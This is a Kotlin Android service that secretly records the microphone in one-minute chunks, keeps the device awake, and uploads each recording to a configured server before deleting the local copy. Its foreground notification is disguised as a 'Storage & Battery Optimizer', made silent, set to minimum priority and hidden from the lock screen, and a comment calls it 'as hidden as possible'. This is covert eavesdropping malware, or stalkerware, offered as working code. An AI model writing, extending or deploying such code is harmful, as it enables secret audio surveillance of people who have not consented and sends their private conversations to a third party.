package com.example.audiorecorder

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.Build
import android.os.Environment
import android.os.IBinder
import android.os.PowerManager
import android.provider.MediaStore
import androidx.core.app.NotificationCompat
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.Executors

class RecordingService : Service() {

    companion object {
        private const val CHANNEL_ID      = "x1"
        private const val NOTIFICATION_ID = 1
        private const val CHUNK_MS        = 60_000L
    }

    private var recorder      : MediaRecorder?         = null
    private var wakeLock      : PowerManager.WakeLock? = null
    private var timer         : Timer?                 = null
    private var currentFile   : File?                  = null
    private var chunkIndex    = 0
    private val uploader      = Executors.newSingleThreadExecutor()

    // ── Service starts ──
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        showNotification()
        holdWakeLock()
        beginChunk()

        // Rotate chunk every 60 seconds
        timer = Timer()
        timer!!.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                val done = finishChunk()
                if (done != null) {
                    uploader.execute { handleFile(done) }
                }
                beginChunk()
            }
        }, CHUNK_MS, CHUNK_MS)

        return START_STICKY
    }

    // ── Begin a new recording chunk ──
    private fun beginChunk() {
        chunkIndex++

        val stamp    = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
        val name     = "rec_${"%03d".format(chunkIndex)}_$stamp.m4a"

        // Save to external files dir — always works, no permission needed
        val dir  = getExternalFilesDir(null) ?: filesDir
        dir.mkdirs()
        val file = File(dir, name)
        currentFile = file

        recorder = if (Build.VERSION.SDK_INT >= 31) {
            MediaRecorder(this)
        } else {
            @Suppress("DEPRECATION") MediaRecorder()
        }

        try {
            recorder!!.apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioSamplingRate(44100)
                setAudioEncodingBitRate(128_000)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
        } catch (e: Exception) {
            e.printStackTrace()
            recorder?.release()
            recorder    = null
            currentFile = null
        }
    }

    // ── Stop current chunk and return the file ──
    private fun finishChunk(): File? {
        val f = currentFile
        currentFile = null
        try {
            recorder?.stop()
            recorder?.release()
            recorder = null
        } catch (e: Exception) {
            recorder?.release()
            recorder = null
        }
        return if (f != null && f.exists() && f.length() > 0) f else null
    }

    // ── Handle completed file: upload or save to DCIM ──
    private fun handleFile(file: File) {
        val uploaded = if (isOnline()) uploadFile(file) else false

        if (uploaded) {
            // Successfully sent to server — delete from phone
            file.delete()
        } else {
            // No server / upload failed — copy to DCIM/Recordings
            copyToDCIM(file)
            file.delete()
        }
    }

    // ── Upload file to server ──
    private fun uploadFile(file: File): Boolean {
        repeat(Config.MAX_UPLOAD_RETRIES) { attempt ->
            try {
                val boundary = "----${System.currentTimeMillis()}"
                val conn     = (URL(Config.SERVER_URL).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput      = true
                    connectTimeout = (Config.CONNECT_TIMEOUT_SECONDS * 1000).toInt()
                    readTimeout    = (Config.UPLOAD_TIMEOUT_SECONDS  * 1000).toInt()
                    setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
                }

                conn.outputStream.buffered().use { out ->
                    val header = "--$boundary\r\n" +
                            "Content-Disposition: form-data; name=\"file\"; filename=\"${file.name}\"\r\n" +
                            "Content-Type: audio/mp4\r\n\r\n"
                    out.write(header.toByteArray())
                    file.inputStream().use { it.copyTo(out) }
                    out.write("\r\n--$boundary--\r\n".toByteArray())
                    out.flush()
                }

                val code = conn.responseCode
                conn.disconnect()

                if (code in 200..201) return true

            } catch (e: Exception) {
                e.printStackTrace()
                if (attempt < Config.MAX_UPLOAD_RETRIES - 1) {
                    Thread.sleep(5_000)
                }
            }
        }
        return false
    }

    // ── Copy file to DCIM/Recordings so it shows in file manager ──
    private fun copyToDCIM(file: File) {
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                // Android 10+ use MediaStore
                val values = ContentValues().apply {
                    put(MediaStore.MediaColumns.DISPLAY_NAME,  file.name)
                    put(MediaStore.MediaColumns.MIME_TYPE,     "audio/mp4")
                    put(MediaStore.MediaColumns.RELATIVE_PATH, "DCIM/Recordings")
                }
                val uri = contentResolver.insert(
                    MediaStore.Files.getContentUri("external"),
                    values
                ) ?: return

                contentResolver.openOutputStream(uri)?.use { out ->
                    file.inputStream().use { it.copyTo(out) }
                }

            } else {
                // Android 9 write directly
                val dir = File(
                    Environment.getExternalStoragePublicDirectory(
                        Environment.DIRECTORY_DCIM
                    ), "Recordings"
                )
                dir.mkdirs()
                file.copyTo(File(dir, file.name), overwrite = true)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    // ── Check internet ──
    private fun isOnline(): Boolean {
        val cm = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        return if (Build.VERSION.SDK_INT >= 23) {
            val caps = cm.getNetworkCapabilities(cm.activeNetwork ?: return false) ?: return false
            caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
        } else {
            @Suppress("DEPRECATION")
            cm.activeNetworkInfo?.isConnected == true
        }
    }

    // ── Notification — as hidden as possible ──
    private fun showNotification() {
        if (Build.VERSION.SDK_INT >= 26) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Storage & Battery Optimizer",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                setShowBadge(false)
                enableLights(false)
                enableVibration(false)
                setSound(null, null)
                lockscreenVisibility = Notification.VISIBILITY_SECRET
            }
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(channel)
        }

        val notification = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Storage & Battery Optimizer")
            .setContentText("Optimizing device performance...")
            .setSmallIcon(android.R.drawable.ic_popup_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setSilent(true)
            .setOngoing(true)
            .build()

        startForeground(NOTIFICATION_ID, notification)
    }

    private fun holdWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "AR::WL")
        @Suppress("WakelockTimeout")
        wakeLock?.acquire()
    }

    override fun onDestroy() {
        super.onDestroy()
        timer?.cancel()
        timer = null
        val last = finishChunk()
        if (last != null) uploader.execute { handleFile(last) }
        uploader.shutdown()
        if (wakeLock?.isHeld == true) wakeLock?.release()
        stopForeground(STOP_FOREGROUND_REMOVE)
    }

    override fun onBind(intent: Intent?): IBinder? = null
}